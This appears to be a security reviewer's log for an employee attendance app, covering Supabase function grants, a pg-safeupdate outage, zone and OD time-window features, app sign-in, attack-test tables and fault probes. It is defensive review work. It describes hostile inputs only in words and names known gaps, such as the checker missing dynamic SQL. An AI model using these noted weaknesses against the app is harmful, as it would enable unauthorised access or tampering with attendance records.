  - **Exposed schemas:** only `public` and `graphql_public`; `net` and `extensions` give PGRST106.
  - The residual stays accepted. pg_net is 0.20.4, and `mail_hook` is empty.
- **Advisors.**
  - **Security** has no ERROR. Its WARNs are all expected:
    - anon may run `backup_done`, `backup_page` and `mail_take`, all behind the key (A-01);
    - authenticated may run 56 definer RPCs, each checking role and rate itself;
    - leaked-password protection is off, which doesn't apply because sign-in is Google only.
  - **INFO:** `rls_enabled_no_policy` on 22 tables. That is intended: those tables are reached only through definer functions.
  - **Performance:** INFO only. No security relevance.
- **Deploy.**
  - CI, deploy and CodeQL are green.
  - The 15 changed files are served byte for byte.
  - The CSP `img-src` is `'self' data: https://tile.openstreetmap.org` (OM-01 as served).
  - HSTS, nosniff, `Referrer-Policy: no-referrer` and `geolocation=(self)` are all present.
  - `/vendor/leaflet-1.9.4/leaflet.js` is cached immutable for a year, and `js/map.js` revalidates.
- **Not yet checked on live:**
  - the map, which needs an HR sign-in;
  - a real code email;
  - a pg_net post to a real web-app URL. That is owner-pending: once `set_mail_url` is run, check one code arrives within seconds. `net._http_response` shows a 302 to `script.googleusercontent.com`, not `ok`, because pg_net does not follow the redirect (corrected 2026-12-30, T-169).
- **Verdict:** nothing in the live results changes S-17. Spec O stays clear.

### Live bug (2026-12-30): `mail_take` refused by pg-safeupdate, and a sweep for other Supabase-only behaviours (T-169)
- **Finding (Medium, availability; found live).** `mail_take` (schema.sql line 2990) deletes in a CTE without a WHERE. Supabase loads pg-safeupdate for PostgREST sessions, so every pull fails with "DELETE requires a WHERE clause" and no code email goes out. PGlite has no safeupdate, so every local test passed. **Nothing leaked:** the error carries no code or address, and the codes expire unused.
- **Fix:** the backend's commit, to be reviewed when its id arrives. A WHERE that keeps the "one statement deletes what it returns" property is enough, for example `where true` or `where id is not null`; a regression test must come with it.
- **Sweep:** all 60 API-callable functions and their callees, in `pg_proc`. The detail is in THREAT_MODEL T-169.
  - **safeupdate:** no other hit. The ON CONFLICT updates are INSERTs, and `set_mail_url` and `new_backup_key` are SQL Editor only.
  - **PostgREST:** no writing function is STABLE or IMMUTABLE, and none returns a set.
  - **Roles:** no FORCE RLS, and no role or config set in API code. The advisory locks are scoped to the transaction.
  - **Timeouts:** Spec O's calls are small; `backup_page` and `export_all` grow with the data (Low, already there before Spec O).
  - **pg_net:** queued, sent after commit, errors swallowed.
- **Correction to the release check:** `net._http_response` will show a 302, not `ok`.
- **Test gap:** the harness can't emulate safeupdate, statement_timeout, a non-superuser owner or PostgREST's read-only mode. I propose static tests over `pg_proc` for the first, third and fourth checks above. The safeupdate test should follow the whole call graph, not just `mail_take`.

### Review of 026158e (backend, the mail_take safeupdate fix): clear
- **Same rows as before.** `delete from private.mail_outbox where true returning *` deletes exactly what the bare DELETE did: every queued row. The aggregate's `filter (where g.expires_at > now())` still returns only the unexpired ones, in id order, and expired ones are still dropped. pg-safeupdate only checks that a WHERE exists, and `where true` is its documented way through. Constant folding happens later, in the planner, after safeupdate's check. To confirm on live: `mail_take` stops answering HTTP 400.
- **The checker (`tests/db/safeupdate.test.js`).** On HEAD it finds only `set_mail_url`'s `delete from private.mail_hook`, which is exempt. That matches my sweep (4c54b19).
  - **Planted cases it catches:**
    - a trigger function;
    - a helper an RPC would call;
    - a `language sql` function;
    - an UPDATE in a CTE;
    - a `$fn$`-quoted body;
    - a WHERE only in a subquery (`delete … using (select … where …)`);
    - a plain `create function`.

    It reads the whole file, not a call graph, so every helper and trigger is covered whether or not an RPC reaches it today. That is stronger than reachability.
- **Info (not blocking):**
  - **Dynamic SQL.** The checker blanks strings, so `execute 'delete from …'` or `execute format('update …')` with no WHERE would pass. Today schema.sql has no dynamic DELETE or UPDATE: every `execute` is an `alter table … add constraint` or a `select` in `backup_page`. A one-line check that no `execute` string names `delete` or `update` would close this.
  - **Exemptions by name.** `NOT_API` is safe only while nothing calls `night_close` or `set_mail_url` and neither has a grant. Both hold today: no other function calls either, and OH-01 and A-01 check the grants.
- **Parity list from the sweep (4c54b19), all unchanged by 026158e:**
  - PostgREST's read-only mode: no writing function is STABLE or IMMUTABLE.
  - No set-returning API function.
  - No FORCE RLS, and no role or config set in API code.
  - Advisory locks are scoped to the transaction.
  - Spec O's calls are small against statement_timeout.
  - pg_net is queued and sent after commit; its `net._http_response` row is a 302.

## S-19 Spec Q: employees see their own zones (2026-12-30): clear, with two Info notes
**Commits reviewed:** backend e5e5175 (`my_zones`); frontend 6e1384e (Show my zones, the phone paste wording) and d1f40ec (a rough fix says so). Spec P is reverted (03b3e86), so S-18 no longer applies.
**Tests at d1f40ec:**
- the security folder passes 144 of 144, with no todo; QZ-01, QZ-02 and QC-01 now run against the real code (d27b716);
- `tests/db/safeupdate.test.js` passes 2 of 2.

THREAT_MODEL 5.31 has T-170 to T-172.

**`my_zones` (grants, and what it reveals).**
- **Access:**
  - it takes no argument, so it answers only for the caller;
  - it is SECURITY DEFINER with `search_path = ''`, and VOLATILE (the default), which matters because `check_rate` writes;
  - the file-wide grants make it executable by authenticated only, not by anon or PUBLIC (QZ-01, A-01);
  - a stranger is refused `not_registered`, and an inactive person `inactive`;
  - it is rate-limited with the reads.
- **The answer:**
  - it is exactly `private.zones_for(me)`, the list `check_in` and `ping_location` judge against (dist_m ≤ radius_m);
  - each zone is a name, centre and radius: no id, creator, scope or person (QZ-02);
  - `on_od_today` reveals only the caller's own OD.

  An employee now sees their supervisor's team zones and HR's zones: by design, the places they already work.
- **Repeat paste:** `create or replace`, no new table, and the grants section re-runs. Pasting schema.sql again is still safe.

**No OpenStreetMap request before the press.**
- checkin.js imports only `my-zones.js`'s `init`, which binds two click handlers and loads nothing.
- The map code is reached only by `await import('./map.js')` inside `open()`, on `#zm-open`'s click.
- index.html neither loads nor preconnects to Leaflet or OpenStreetMap (QC-01, 9/9 planted faults caught).
- Leaflet, and so the tiles, load only through map.js.

**The position stays on the device.**
- `here()` is read on the device and drawn as a Leaflet circle marker.
- The only server call is `rpc('my_zones')`, with no arguments.
- There is no fetch, beacon, socket, postMessage or storage in `js/my-zones.js`.

Tiles around the position reveal the rough area to OpenStreetMap, as Q5 discloses (T-171, T-172). The card says "shown on this screen only; it is not saved or sent", which is true.

**The text line does not overstate.**
- **"Inside":** the same rule as `check_in`, `distanceM` (the JavaScript `dist_m`, checked against the database in tests/geo-distance.test.js) ≤ the radius, nearest centre first.
- **"About N m outside":** measured to the nearest circle's edge.
- **A rough fix (d1f40ec):** missing, negative or over 150 m accuracy (`accuracyOk`, the same bound as `position_ok`, inclusive) says "too rough for check-in" and claims neither inside nor outside.
- **OD:** comes from the server's `on_od_today`.
- **Every claim** ends with "The map is a guide; check-in decides".
- **Text only:** the line is set through `textContent`, and zone names reach Leaflet as text (OM-03).

**Info (not blocking):**
1. **Permission windows and WFH.** The line can say "outside" when check-in would still succeed: inside an approved permission window, where the zone check is skipped, and for `wfh_eligible` people, who are marked WFH instead of refused. That understates; it never overstates. Adding these is Spec Q's scope call, not a security one.
2. **A fresh reading at check-in.** The line judges one reading, and check-in takes a fresh one. A person near the edge may see "inside" and then get `out_of_zone`. The guide sentence covers this, and nothing is written on a refusal.

## S-20 Spec Q follow-up, d1f40ec..dde5009 (2026-12-30): clear
**Commits:**
- 7051ffc, a wording change, which the master checked;
- d44be22, the tester's tests;
- dde5009, which changes js/map.js and js/my-zones.js.

At dde5009 the security folder passes 144 of 144.

**dde5009:**
- **Zone names on the employee map:** they use a permanent tooltip, always shown. The label is still the same `el('span', {}, z.name)` text node, so no HTML reaches Leaflet (OM-03). History and Zones keep the hover tooltip.
- **The zoom flip:** `pins(list, false)` and `fitAll` with `animate: false` make one fit per reading. This changes only the view, and asks for no extra tiles beyond the new view.
- **Focus:** it moves to `#zm-again` once the pressed button hides.

There is no new request, storage, message or call: `rpc('my_zones')` is still the only one, and `open()` still runs only on `#zm-open`'s click (QC-01). Nothing in S-19 changes.

## S-21 Spec R1: zones for chosen people, f053d7a (2026-12-31): clear, with three Info notes

I reviewed f053d7a's schema diff in full:
- `zones.kind` and its trigger and backfill;
- `zones_kind_scope`;
- `public.zone_people`;
- `upsert_zone`, `zone_json`, `zones_for`, `deletable_zone`;
- `export_all`.

I wrote the RZ block in `security/db.attack.test.js` from THREAT_MODEL T-173 to T-177:

| Test | Threat | What it checks |
|---|---|---|
| RZ-01 | T-173 | 19 calls that must give `forbidden` and 16 that must give `invalid_input` (counting the four non-uuid lists), and that none of them writes a zone, a chosen person or an audit row. A `kind` key in the call is ignored. |
| RZ-02 | T-174 | `zone_people` has RLS on, no policy and no grant. anon, employees, supervisors and HR cannot select, insert, update or delete it directly. `zone_people_of` cannot be called. |
| RZ-03 | T-175 | The `people` list goes only to who may edit the zone. A supervisor gets no list of HR's or another team's people, and doesn't see those zones at all. |
| RZ-04 | T-176 | `my_zones` and `zones_for` agree, and `check_in` follows them. A chosen zone stops counting when the person changes team, or their supervisor is made inactive or demoted. |
| RZ-05 | T-177 | A list change writes one audit row, by id. Neither a reordered list nor a no-op writes one. No name or email goes in. |

**Fault probe.** I planted 12 schema faults, one at a time, and RZ caught 10. The other two are covered elsewhere:
- **Duplicate ids** (with the distinct check removed): `unique (zone_id, person_id)` still refuses the list. upsert_zone's handler turns any constraint violation or data exception into `invalid_input`.
- **`people` on every zone** (with the `can_edit` guard removed from `zone_json`): this can't be reached today. `get_zones` shows a supervisor only Everyone zones and their own, and `upsert_zone` returns only the caller's own zone, so every 'people' zone a supervisor can see is one they may edit. The guard is defence in depth. Keep it.

**Notes (Info, no change needed):**
1. **Decision on T-175.** A supervisor no longer sees HR's chosen-people zones at all. They still see HR's Everyone zones, as before. This means a supervisor can't tell that one of their team is on an HR zone. I think that's the right trade-off: it shows less.
2. **Backup lag.** Until `scripts/backup` carries `zone_people` (devops has it in progress in `lib.mjs`, not yet committed), a restore brings back 'people' zones with no one on them. They then count for nobody. But if those were a person's only zones, that person has no zones, and so may check in anywhere. Devops' TABLES and restore change must land before R goes live (RB-01).
3. **No cap on the list's length.** A supervisor's 2000 random ids are refused at the first one, and HR's at the active check. The write budget (30 a minute) bounds the cost, so no cap is needed for about 120 staff.

**Other checks:**
- Non-uuid strings in `people` give `invalid_input`, not Postgres text. RZ-01 covers this.
- No profile or zone is ever hard-deleted, so `zone_people`'s two foreign keys can't block anything.
- `export_all` is HR only (`require_hr`).
- The backfill (`where kind is null`) passes pg-safeupdate.

## S-22 Spec R2: OD with a time window, 59ffdd4 (2026-12-31): one Medium finding for the master, otherwise clear

I reviewed 59ffdd4's schema diff in full:
- `od_requests.from_min` and `to_min`, and `od_requests_window`;
- `request_od`, `decide_od`, `od_json`;
- `private.in_od`, `od_end`, `close_at` (which replace `on_od`);
- `check_in`, `ping_location`, `auto_checkout`, `night_close`, `my_zones`.

`check_team_decider` did only one thing for HR, refuse their own request, and decide_od keeps that rule, so dropping the call loses nothing. The three new private functions can't be called by anyone signed in (Z-03's list of callable functions is unchanged).

QZ-02 is updated for `od` in place of `on_od_today`. With an approved OD, `od` is exactly `{from, to}`: no id, place, reason or decider, and never another person's.

I wrote the RO block in `security/db.attack.test.js` from THREAT_MODEL T-178 to T-180. It adds to backend's `tests/db/od_window.test.js` rather than repeating it:

| Test | Threat | What it checks |
|---|---|---|
| RO-01 | T-178 | `request_od` refuses each of these as `invalid_input`: 18 hostile `from`/`to` values (a trailing newline, spaces, `;`, a quote injection, fullwidth digits, negatives, 23:59 to 00:00, 18:30:01, 18:31, 23:59, 10 kB strings, objects, arrays, booleans, empty). Nobody may ask for a colleague or another team. anon is denied. Nothing is written. 18:30 is accepted. |
| RO-02 | T-179 | `decide_od` refuses supervisors, employees, and HR deciding their own; HR deciding another HR's works. An approved window can't be widened (`overlap`) or decided again. No role reads or writes `od_requests` directly. |
| RO-03 | T-180 | Only one's own approved OD, today, inside its window, lifts the zone rule (not a pending, rejected or tomorrow's one, and not at 10:59 or 15:01). Pings inside the window are never judged. After it, two outside readings stamp the OD end. A reading from before the window doesn't count. The 18:30 job never stamps before the last ON, nor after 18:30. |
| RO-04 | T-180 | Marked to-do: finding 1 below. |

**Fault probe.** I planted 12 schema faults, one at a time, and RO and QZ caught 11. The one left, removing request_od's 18:30 cap, is still refused by the table's `od_requests_window` check, which request_od's handler turns into `invalid_input`.

**Finding 1 (Medium; for the master).** `private.close_at` cuts the day at the OD end for everyone. That includes the two groups ping_location exempts:
- **WFH people.** Their pings are never judged, so `last_inside_at` never moves. Example: a WFH person on OD from 11:00 to 15:00 who works from home until 18:30 is closed at 15:00, so their hours are understated.
- **People with no zones.** They may check in anywhere, so they are never "seen inside" either. Backend's own test expects this person (e1, no zone) to be closed at 15:00.

This is wrong attendance, not a breach, but T-180 asks that the evening jobs never close a day wrongly. **Fix (backend):** `close_at` should apply the OD-end cut only when ping_location would have judged the person, that is, not `wfh_eligible` and with zones (`exists (select 1 from private.zones_for(...))`). RO-04 holds this and is marked to-do until the master decides; if the master keeps today's rule, I'll delete RO-04.

**Notes (Info):**
1. `in_od` counts minutes and includes both ends, while `od_end` is the exact end time. So during the end minute (15:00:00 to 15:00:59) a ping is still not judged. That's one minute of grace and harmless.
2. HR may approve an OD for any day, as before. Only a supervisor had a date limit (`sup_days`), and supervisors no longer decide.

## S-23 Spec S, the website's app side, 2bcc04c and 0dfb91a (2026-12-31): clear, with four Info notes

I reviewed these files: `js/app-mode.js` and `js/app-page.js` (new); the changes to `js/api.js`, `js/app.js` and `js/checkin.js`; and the new "Android app" section in `index.html`. 0dfb91a switches the return address to the custom scheme `com.ippe.attendance://login-callback`, and makes the download a plain link to our GitHub `releases/latest`, with no version check and no CSP change.

The master's seven points, each held by a test in `security/frontend.attack.test.js`:

| Point | Verdict | Test |
|---|---|---|
| Turnstile before both sign-ins | `await gate.verify()` comes first in the one sign-in handler, before `signInApp` and before `signInWithOAuth`. Nothing else starts a sign-in. | SA-12 |
| Return address and code check | `returnCode` takes only `com.ippe.attendance://login-callback?` with a code of 10 to 128 `[\w-]` characters. These are all refused: another case, a suffix, a lookalike scheme, `intent:`, https, an error return, a bad or overlong code, a non-string. `finishSignIn` never exchanges a refused address. `signInApp` opens only an https sign-in address, with `skipBrowserRedirect`. | SA-04 |
| PKCE verifier stays in the app | `flowType: 'pkce'` in both clients, and the verifier sits in the client's own storage. Another app that takes the scheme, or a planted `appUrlOpen` link, gets a code that's useless without this web view's verifier. | SA-04 |
| localStorage only when native | It is used in one place in `js/`, the `inApp()` branch of `api.js`. `inApp()` is true only when `isNativePlatform()` returns exactly `true`; a missing value, a truthy string, a property, or an exception all give false. | SA-05 |
| No idle sign-out in the app | `session.start` is skipped only under `if (!inApp())`. Signing out stops the location service and signs out locally. | SA-05 |
| HR screens hidden in the app | `appSections` leaves HR their own six screens in the app, and changes nothing on the website or for other roles. This is only what the page shows: roles are enforced by the server (RLS and `private.me()`), as T-186 says. | SA-14 |
| p_app only from the app | There is one use in `js/`: `check_in`'s `...(inApp() && { p_app: true })`. Faking it from a browser is the accepted T-182; the server's S5 job and the `app_only` switch you've ordered are what hold it. I'll attack those when they land. | SA-13 |

Two more tests:
- **SA-02 (T-183):** the location service drops readings flagged `simulated`, broken ones (NaN, out of range, not numbers), and any second reading within 2 minutes. It sends nothing once stopped.
- **SA-15:** `app-mode.js` and `app-page.js` have no network call, message or storage of their own, and use only the three plugins they need (App, BackgroundGeolocation, Browser). The page's only outside links are our release page and the OpenStreetMap copyright page.

**Fault probe.** I planted 15 frontend faults, one at a time, and the frontend attack tests caught all 15.

**Notes (Info):**
1. **The custom scheme, not an App Link.** T-185 preferred an App Link. With PKCE, a hijacked code is useless, so the scheme is acceptable. The manifest's single intent filter for it (SA-04's manifest half) and SA-06 and SA-07 wait for `android/` and `capacitor.config`.
2. **A lost phone stays signed in.** With no idle sign-out, it stays signed in until HR makes the person inactive, which stops every call at once, or until the person signs out. That's the accepted T-186 trade-off. The phone's own screen lock is the first defence.
3. **`inApp()` is read once, when `api.js` loads.** If the native bridge arrived late, the app would fall back to sessionStorage. That fails safe: the person just signs in again.
4. **External links in the shell.** The release link has no `target`, so in the app it relies on the shell opening other origins in the phone's browser, with no `allowNavigation` entries. SA-07 checks that once `capacitor.config` is in the repo.
